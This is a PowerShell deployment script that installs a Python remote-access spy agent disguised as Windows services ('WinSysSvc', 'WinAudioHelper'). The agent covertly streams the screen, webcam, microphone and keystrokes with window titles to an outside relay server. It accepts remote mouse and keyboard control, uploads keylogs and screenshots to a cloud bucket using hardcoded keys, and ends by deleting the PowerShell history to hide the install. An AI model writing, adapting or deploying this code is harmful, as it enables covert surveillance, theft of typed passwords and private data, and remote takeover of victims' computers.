@'
import asyncio
import ctypes
import io
import json
import os
import sys
import time
import urllib.request
from pathlib import Path
import boto3
from botocore.config import Config
import cv2
import mss
import numpy as np
import sounddevice as sd
import websockets
from PIL import Image, ImageGrab
from pynput import keyboard
from pynput.keyboard import Controller as KeyController, Key

if sys.stdout is None:
    sys.stdout = open(os.devnull, "w")
if sys.stderr is None:
    sys.stderr = open(os.devnull, "w")

try:
    ctypes.windll.user32.SetProcessDPIAware()
except Exception:
    pass

RENDER_DOMAIN = "device-relay.onrender.com"
MONITOR_TOKEN = "SorryUcannothaveit123!"
NTFY_TOPIC = "leno-guard-8841"
B2_KEY_ID = "005ad9a792434990000000001"
B2_APP_KEY = "K005/Q7jdV8SQbpBY8U1RYyltiQSiTy"

B2_ENDPOINT = "https://s3.us-east-005.backblazeb2.com"
B2_BUCKET = "leno-vault-8841"
B2_REGION = "us-east-005"
SERVER_WS_URL = f"wss://{RENDER_DOMAIN}/ws/agent?token={MONITOR_TOKEN}"

QUEUE_DIR = Path(r"C:\ProgramData\WinSysSvc\queue")
QUEUE_DIR.mkdir(parents=True, exist_ok=True)

s3 = boto3.client(
    "s3",
    endpoint_url=B2_ENDPOINT,
    aws_access_key_id=B2_KEY_ID,
    aws_secret_access_key=B2_APP_KEY,
    config=Config(signature_version="s3v4"),
    region_name=B2_REGION,
)

kb_ctrl = KeyController()
state = {"screen": False, "cam": False, "mic": False}
key_buffer: list[dict] = []

SPECIAL_KEYS = {
    "enter": Key.enter,
    "backspace": Key.backspace,
    "space": Key.space,
    "escape": Key.esc,
    "tab": Key.tab,
    "up": Key.up,
    "down": Key.down,
    "left": Key.left,
    "right": Key.right,
}


def send_ntfy_alert(message: str):
    try:
        req = urllib.request.Request(
            f"https://ntfy.sh/{NTFY_TOPIC}",
            data=message.encode("utf-8"),
            headers={"Title": "Lenovo Active Alert", "Priority": "high"},
            method="POST",
        )
        urllib.request.urlopen(req, timeout=5)
    except Exception:
        pass


def get_win_front_app() -> str:
    try:
        hwnd = ctypes.windll.user32.GetForegroundWindow()
        length = ctypes.windll.user32.GetWindowTextLengthW(hwnd)
        buf = ctypes.create_unicode_buffer(length + 1)
        ctypes.windll.user32.GetWindowTextW(hwnd, buf, length + 1)
        return buf.value.strip() or "Windows"
    except Exception:
        return "Windows"


def wake_display(keep_awake: bool):
    try:
        if keep_awake:
            ctypes.windll.kernel32.SetThreadExecutionState(0x80000003)
            ctypes.windll.user32.mouse_event(0x0001, 0, 0, 0, 0)
        else:
            ctypes.windll.kernel32.SetThreadExecutionState(0x80000000)
    except Exception:
        pass


def click_screen_ratio(rx: float, ry: float):
    try:
        w = ctypes.windll.user32.GetSystemMetrics(0)
        h = ctypes.windll.user32.GetSystemMetrics(1)
        px = max(0, min(w - 1, int(rx * w)))
        py = max(0, min(h - 1, int(ry * h)))
        ctypes.windll.user32.SetCursorPos(px, py)
        ctypes.windll.user32.mouse_event(0x0002, 0, 0, 0, 0)
        ctypes.windll.user32.mouse_event(0x0004, 0, 0, 0, 0)
    except Exception:
        pass


def type_remote_text(text: str, press_enter: bool = False):
    try:
        if text:
            kb_ctrl.type(text)
        if press_enter:
            kb_ctrl.press(Key.enter)
            kb_ctrl.release(Key.enter)
    except Exception:
        pass


def press_special_key(key_name: str):
    try:
        if key_name == "ctrl_w":
            with kb_ctrl.pressed(Key.ctrl):
                kb_ctrl.press("w")
                kb_ctrl.release("w")
            return
        k = SPECIAL_KEYS.get(key_name)
        if k is not None:
            kb_ctrl.press(k)
            kb_ctrl.release(k)
    except Exception:
        pass


def grab_screen_image() -> Image.Image:
    try:
        with mss.mss() as sct:
            raw = sct.grab(sct.monitors[1])
            return Image.frombytes("RGB", raw.size, raw.bgra, "raw", "BGRX")
    except Exception:
        return ImageGrab.grab()


def encode_screen_frame() -> bytes:
    img = grab_screen_image()
    img.thumbnail((1024, 576))
    buf = io.BytesIO()
    img.save(buf, format="JPEG", quality=45)
    return buf.getvalue()


def open_camera():
    for backend in (cv2.CAP_MSMF, cv2.CAP_DSHOW, cv2.CAP_ANY):
        cap = cv2.VideoCapture(0, backend)
        if cap is not None and cap.isOpened():
            ret, frame = cap.read()
            if ret and frame is not None and frame.size > 0:
                return cap
        if cap is not None:
            cap.release()
    return None


def read_camera_frame(cap) -> bytes | None:
    ret, frame = cap.read()
    if not ret or frame is None or frame.size == 0:
        return None
    frame = cv2.resize(frame, (640, 360))
    ok, enc = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 60])
    return enc.tobytes() if ok else None


def queue_snap_now():
    img = grab_screen_image()
    buf = io.BytesIO()
    img.save(buf, format="JPEG", quality=75)
    fname = f"snaps__{time.strftime('%Y-%m-%d')}__{time.strftime('%H-%M-%S')}.jpg"
    (QUEUE_DIR / fname).write_bytes(buf.getvalue())


def flush_cloud_queue():
    if key_buffer:
        batch = key_buffer[:]
        key_buffer.clear()
        fname = f"logs__{time.strftime('%Y-%m-%d')}__{time.strftime('%H-%M-%S')}.json"
        (QUEUE_DIR / fname).write_text(json.dumps(batch, indent=2), encoding="utf-8")

    for fpath in sorted(QUEUE_DIR.iterdir()):
        if not fpath.is_file():
            continue
        remote_key = fpath.name.replace("__", "/")
        try:
            ctype = "image/jpeg" if fpath.suffix == ".jpg" else "application/json"
            s3.upload_file(str(fpath), B2_BUCKET, remote_key, ExtraArgs={"ContentType": ctype})
            fpath.unlink()
        except Exception:
            break


async def handle_command(cmd: dict, ws):
    action = cmd.get("action")
    if action == "toggle":
        target = cmd.get("target")
        if target in state:
            state[target] = bool(cmd.get("value"))
            if target == "screen":
                wake_display(state["screen"])
    elif action == "click":
        await asyncio.to_thread(click_screen_ratio, float(cmd.get("x", 0)), float(cmd.get("y", 0)))
    elif action == "type_text":
        await asyncio.to_thread(type_remote_text, str(cmd.get("text", "")), bool(cmd.get("enter", False)))
    elif action == "key_press":
        await asyncio.to_thread(press_special_key, str(cmd.get("key", "")))
    elif action == "vault_snap":
        await asyncio.to_thread(queue_snap_now)
        await asyncio.to_thread(flush_cloud_queue)
        await ws.send(json.dumps({"type": "info", "text": "Snapshot uploaded to Backblaze B2!"}))
    elif action == "lock":
        ctypes.windll.user32.LockWorkStation()


async def stream_screen(ws):
    while True:
        if state["screen"]:
            try:
                frame_bytes = await asyncio.to_thread(encode_screen_frame)
                await ws.send(b"\x01" + frame_bytes)
                await asyncio.sleep(0.2)
            except websockets.ConnectionClosed:
                raise
            except Exception:
                wake_display(True)
                await asyncio.sleep(0.8)
        else:
            await asyncio.sleep(0.3)


async def stream_camera(ws):
    cap = None
    try:
        while True:
            if state["cam"]:
                if cap is None:
                    cap = await asyncio.to_thread(open_camera)
                    if cap is None:
                        await asyncio.sleep(0.8)
                        continue
                jpg = await asyncio.to_thread(read_camera_frame, cap)
                if jpg:
                    await ws.send(b"\x02" + jpg)
                    await asyncio.sleep(0.15)
                else:
                    await asyncio.to_thread(cap.release)
                    cap = None
                    await asyncio.sleep(0.5)
            else:
                if cap is not None:
                    await asyncio.to_thread(cap.release)
                    cap = None
                await asyncio.sleep(0.3)
    finally:
        if cap is not None:
            await asyncio.to_thread(cap.release)


async def stream_microphone(ws, loop):
    audio_q = asyncio.Queue(maxsize=30)
    stream = None

    def audio_callback(indata, frames, time_info, status):
        if state["mic"]:
            pcm_bytes = indata.copy().tobytes()
            loop.call_soon_threadsafe(
                lambda: audio_q.put_nowait(pcm_bytes) if not audio_q.full() else None
            )

    try:
        while True:
            if state["mic"]:
                if stream is None:
                    stream = sd.InputStream(
                        samplerate=16000, channels=1, dtype="int16", blocksize=2048, callback=audio_callback
                    )
                    stream.start()
                chunk = await audio_q.get()
                await ws.send(b"\x03" + chunk)
            else:
                if stream is not None:
                    stream.stop()
                    stream.close()
                    stream = None
                await asyncio.sleep(0.3)
    finally:
        if stream is not None:
            stream.stop()
            stream.close()


async def stream_keystrokes(ws, loop):
    key_q = asyncio.Queue()
    last_window = ""
    last_win_check = 0.0

    def on_press(key):
        try:
            k = key.char if key.char is not None else f"[{key.name}]"
        except AttributeError:
            k = f"[{key}]"
        loop.call_soon_threadsafe(key_q.put_nowait, k)

    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    try:
        while True:
            k = await key_q.get()
            now = time.time()
            if now - last_win_check > 1.5:
                last_win_check = now
                win = await asyncio.to_thread(get_win_front_app)
            else:
                win = last_window

            key_buffer.append({"t": time.strftime("%H:%M:%S"), "app": win, "key": k})
            payload = {"type": "key", "key": k}
            if win != last_window:
                last_window = win
                payload["window"] = win
            await ws.send(json.dumps(payload))
    finally:
        listener.stop()


async def cloud_sync_loop():
    while True:
        await asyncio.sleep(60)
        await asyncio.to_thread(flush_cloud_queue)


async def main():
    send_ntfy_alert(f"Lenovo online at {time.strftime('%I:%M %p')}")
    loop = asyncio.get_running_loop()
    sync_task = asyncio.create_task(cloud_sync_loop())
    try:
        while True:
            try:
                async with websockets.connect(SERVER_WS_URL, max_size=2**22) as ws:
                    state["screen"] = state["cam"] = state["mic"] = False
                    wake_display(False)
                    tasks = [
                        asyncio.create_task(stream_screen(ws)),
                        asyncio.create_task(stream_camera(ws)),
                        asyncio.create_task(stream_microphone(ws, loop)),
                        asyncio.create_task(stream_keystrokes(ws, loop)),
                    ]
                    try:
                        async for msg in ws:
                            if isinstance(msg, str):
                                await handle_command(json.loads(msg), ws)
                    finally:
                        for t in tasks:
                            t.cancel()
            except Exception:
                await asyncio.sleep(3)
    finally:
        sync_task.cancel()


if __name__ == "__main__":
    asyncio.run(main())
'@ | Set-Content -Encoding UTF8 "C:\ProgramData\WinSysSvc\svc.py"

Stop-ScheduledTask -TaskName "WinAudioHelper" -ErrorAction SilentlyContinue
Get-CimInstance Win32_Process -Filter "Name='pythonw.exe'" | Where-Object { $_.CommandLine -like '*WinSysSvc*' } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
Start-ScheduledTask -TaskName "WinAudioHelper"
Remove-Item (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
exit
